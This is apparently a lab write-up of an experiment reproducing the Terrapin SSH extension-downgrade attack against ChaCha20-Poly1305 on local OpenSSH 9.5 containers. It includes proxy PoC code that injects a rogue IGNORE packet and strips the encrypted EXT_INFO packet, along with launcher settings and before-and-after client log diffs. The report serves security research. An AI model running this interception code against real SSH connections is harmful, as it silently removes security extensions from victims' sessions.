# Experiment 2 — ChaCha20-Poly1305 Extension Downgrade

## 1. Objective and experimental setup

This experiment reproduces the SSH extension-downgrade mechanism against ChaCha20-Poly1305 by combining receive-counter manipulation with removal of the server's initial encrypted EXT_INFO packet. A direct connection provides the baseline for comparison with a connection passing through the attack proxy.

The recorded result shows an additional SSH_MSG_IGNORE at the attacked client, disappearance of the baseline EXT_INFO entries, and continued communication through user authentication.

| Component | Configuration | Role |
|---|---|---|
| Client | OpenSSH 9.5, as identified in the client log | Establishes direct and proxied connections as user `victim` |
| Server | OpenSSH 9.5, as identified in the remote version string | Performs key exchange and advertises extensions |
| Proxy | ChaCha20-Poly1305 extension-downgrade PoC | Inserts an IGNORE packet and removes the initial encrypted server response suffix intended to contain EXT_INFO |
| Server endpoint | 127.0.0.1:2200 | Direct connection and proxy target |
| Proxy endpoint | 127.0.0.1:2201 | Attacked client connection |
| Negotiated cipher | chacha20-poly1305@openssh.com | Used in both directions in both recordings |

The supplied launchers use Docker host networking and provide OpenSSH 9.5p1 images. The recorded version strings identify both endpoints as OpenSSH 9.5.

## 2. Launcher configuration and comparison procedure

The artifact project contains `scripts/test-ext-downgrade.sh` and a local variant, `scripts/test-ext-downgrade-local.sh`. Both implement the direct-versus-proxied comparison. The exact historical invocation was not retained; the procedure below describes the inspected launchers and recorded configuration.

### Server and proxy

```bash
SERVER_PORT=2200
POC_PORT=2201
```

For the ChaCha20-Poly1305 variant, the server is restricted to:

```bash
-o Ciphers=chacha20-poly1305@openssh.com
```

The selected proxy image is:

```bash
POC_IMAGE="terrapin-artifacts/ext-downgrade-chacha20-poly1305"
```

Its destination arguments are:

```bash
--proxy-port $POC_PORT --server-ip "127.0.0.1" --server-port $SERVER_PORT
```

### Client

The OpenSSH 9.5p1 client selection uses:

```bash
CLIENT_IMAGE="terrapin-artifacts/openssh-client:9.5p1"
```

Both client runs enable verbose logging and offer the following algorithms:

```bash
-vvv -o Ciphers=chacha20-poly1305@openssh.com,aes128-cbc \
  -o MACs=hmac-sha2-256-etm@openssh.com
```

The direct run connects to port 2200; the attacked run connects to port 2201. Although the client offers CBC as well, both recorded connections negotiate ChaCha20-Poly1305. Its authentication is integrated into the cipher, reflected by `MAC: <implicit>` in the logs.

### Execution sequence

1. Select the server, client, and ChaCha20-Poly1305 attack variant.
2. Start the proxy.
3. Start a server container for the direct connection and run the baseline client.
4. Stop the baseline containers and start a server container for the proxied connection.
5. Run the attacked client through the proxy.
6. Capture server, client, and proxy logs and compare the direct and attacked recordings.

The original launcher deletes its temporary log directory after comparison. The local variant retains that directory and skips the initial image-build step.

## 3. Attack implementation

The implementation is `pocs/ext-downgrade/ext_downgrade_chacha20_poly1305.py` in the artifact project.

### IGNORE packet

```python
rogue_msg_ignore = unhexlify('0000000C060200000000000000000000')
```

| Field | Value | Meaning |
|---|---|---|
| Packet length | 0000000C | 12 bytes following the four-byte length field |
| Padding length | 06 | Six bytes of padding |
| Message type | 02 | SSH_MSG_IGNORE |
| Data-string length | 00000000 | Empty string |
| Padding | Six zero bytes | Completes the serialized packet |

The complete packet is 16 bytes. The client ignores its contents but advances its receive sequence counter when processing it.

### Handshake forwarding and insertion

The proxy first exchanges version strings and forwards both KEXINIT messages. It then forwards the client's key-exchange initiation and injects the IGNORE toward the client:

```python
client_kex_init = client_socket.recv(35000)
server_socket.send(client_kex_init)
client_socket.send(rogue_msg_ignore)
sleep(0.5)
server_response = server_socket.recv(35000)
```

The IGNORE precedes forwarding the server's key-exchange reply and NEWKEYS. It therefore reaches the client before the new incoming encryption keys become active. The half-second delay is intended to allow the server response, including EXT_INFO, to accumulate before the read.

### Removal of the encrypted suffix

```python
server_kex_reply_length = LENGTH_FIELD_LENGTH + int.from_bytes(
    server_response[:LENGTH_FIELD_LENGTH], byteorder='big')
server_newkeys_start = server_kex_reply_length
server_newkeys_length = LENGTH_FIELD_LENGTH + int.from_bytes(
    server_response[server_newkeys_start:
                    server_newkeys_start + LENGTH_FIELD_LENGTH],
    byteorder='big')
server_extinfo_start = server_newkeys_start + server_newkeys_length
client_socket.send(server_response[:server_extinfo_start])
```

`LENGTH_FIELD_LENGTH` is four. The code uses the unencrypted lengths of KEX_REPLY and NEWKEYS to locate the start of the following encrypted data. It forwards only the prefix ending after NEWKEYS, omitting the remainder of the buffer intended to contain EXT_INFO. It does not need to decrypt EXT_INFO.

After this operation, two forwarding threads relay traffic in both directions.

This is a laboratory PoC with assumptions about TCP read boundaries: it expects the relevant server messages to be present in one read and discards the entire suffix of that buffer. The delay supports that assumption but does not provide general TCP stream framing.

### Sequence-counter alignment

Experiment 1 introduced a counter offset and left it uncompensated. This experiment combines the extra pre-encryption packet with deletion of one encrypted packet.

Let `s` denote the sequence number the server assigns to EXT_INFO:

| Event | Server packet sequence | Client expectation |
|---|---|---|
| Extra IGNORE processed before NEWKEYS | Server has not sent this extra packet | Client advances one additional position |
| Server sends EXT_INFO | s | Client is already expecting s + 1 after the key transition |
| Proxy removes EXT_INFO | Packet s is withheld | Client does not process that encrypted packet |
| Next server packet arrives | s + 1 | Client expects s + 1 |

These values illustrate the mechanism, rather than direct counter measurements. Under the affected ChaCha20-Poly1305 construction, later packets can be processed once the sequence numbers align; deleting the first encrypted packet does not introduce CBC-style chaining damage.

## 4. Recorded evidence

### Cipher and endpoint versions

Both client recordings contain:

```text
debug1: Local version string SSH-2.0-OpenSSH_9.5
debug1: Remote protocol version 2.0, remote software version OpenSSH_9.5
debug1: kex: server->client cipher: chacha20-poly1305@openssh.com MAC: <implicit> compression: none
debug1: kex: client->server cipher: chacha20-poly1305@openssh.com MAC: <implicit> compression: none
```

This establishes the same endpoint versions and negotiated cipher for the baseline and attacked connections.

### Proxy execution

The [proxy log](terrapin-artifacts-poc.txt) records:

```text
[+] Performing extension downgrade
[+] Downgrade performed. Spawning new forwarding threads to handle client connection from now on.
```

These diagnostics identify execution of the attack routine. The client comparison provides the independent observable evidence of its effect.

### Additional IGNORE at the attacked client

The [client diff](terrapin-artifacts-client.txt.diff) includes:

```diff
73a74,75
> debug3: receive packet: type 2
> debug3: Received SSH2_MSG_IGNORE
```

In this normal-format diff, `<` denotes the direct recording and `>` denotes the attacked recording. The additional lines establish that the attacked client processed an IGNORE message absent from the baseline at this point.

### EXT_INFO present in the baseline and absent under attack

The same diff contains:

```diff
104,108d105
< debug3: receive packet: type 7
< debug1: SSH2_MSG_EXT_INFO received
< debug1: kex_input_ext_info: server-sig-algs=<ssh-ed25519,sk-ssh-ed25519@openssh.com,ecdsa-sha2-nistp256,ecdsa-sha2-nistp384,ecdsa-sha2-nistp521,sk-ecdsa-sha2-nistp256@openssh.com,webauthn-sk-ecdsa-sha2-nistp256@openssh.com,ssh-dss,ssh-rsa,rsa-sha2-256,rsa-sha2-512>
< debug1: kex_ext_info_check_ver: publickey-hostbound@openssh.com=<0>
< debug1: kex_ext_info_check_ver: ping@openssh.com=<0>
```

The direct client receives EXT_INFO and its extension entries. These lines disappear from the attacked recording. The implementation removes the packet in transit; the client does not receive and then discard it.

| Extension advertisement removed | Purpose |
|---|---|
| server-sig-algs | Communicates server-supported signature algorithms for public-key authentication |
| publickey-hostbound@openssh.com | Advertises host-bound public-key authentication support |
| ping@openssh.com | Advertises the OpenSSH ping/pong extension associated with its keystroke-timing countermeasures |

The observed downgrade is loss of these extension advertisements. The negotiated transport cipher remains ChaCha20-Poly1305.

### Key exchange and authentication continue

The attacked client records:

```text
debug1: SSH2_MSG_NEWKEYS sent
debug1: expecting SSH2_MSG_NEWKEYS
debug1: SSH2_MSG_NEWKEYS received
```

It subsequently reaches:

```text
debug1: Authentications that can continue: publickey,password,keyboard-interactive
debug1: Next authentication method: publickey
debug1: Next authentication method: keyboard-interactive
debug1: Next authentication method: password
```

These excerpts occur at separate points in the attacked log. They show that the connection proceeds beyond key exchange and exchanges authentication messages despite the missing EXT_INFO.

Both recordings ultimately end with:

```text
victim@127.0.0.1: Permission denied (publickey,password,keyboard-interactive).
```

Authentication rejection occurs in the baseline as well as the attacked connection. It does not negate the extension-removal result: encrypted communication continued through authentication, although neither recording establishes a successful account login.

## 5. Result and interpretation

| Criterion | Direct connection | Attacked connection |
|---|---|---|
| Negotiated cipher | ChaCha20-Poly1305 | ChaCha20-Poly1305 |
| Additional pre-NEWKEYS IGNORE | Absent at the corresponding point | Received |
| NEWKEYS exchange | Completed | Completed |
| EXT_INFO and extension entries | Received | Absent |
| User authentication exchange | Reached | Reached |
| Final authentication result | Permission denied | Permission denied |

The recorded experiment successfully reproduces the core ChaCha20-Poly1305 extension-downgrade mechanism: one injected IGNORE advances the client's receive counter, while removal of EXT_INFO compensates for that offset so later encrypted communication can continue.

This differs from Experiment 1, where the counter offset remains uncompensated and the connection terminates with a corrupted-packet error. Here, the client progresses through authentication without receiving the server's extension information.

The evidence establishes successful extension removal in this recorded comparison. It does not measure a repeated-trial success rate or independently demonstrate a weaker signature being selected or a change in keystroke-timing behavior.

## Artifacts

- [Direct client log](terrapin-artifacts-client-direct.txt)
- [Attacked client log](terrapin-artifacts-client-poc.txt)
- [Client comparison](terrapin-artifacts-client.txt.diff)
- [Direct server log](terrapin-artifacts-server-direct.txt)
- [Attacked server log](terrapin-artifacts-server-poc.txt)
- [Server comparison](terrapin-artifacts-server.txt.diff)
- [Proxy log](terrapin-artifacts-poc.txt)

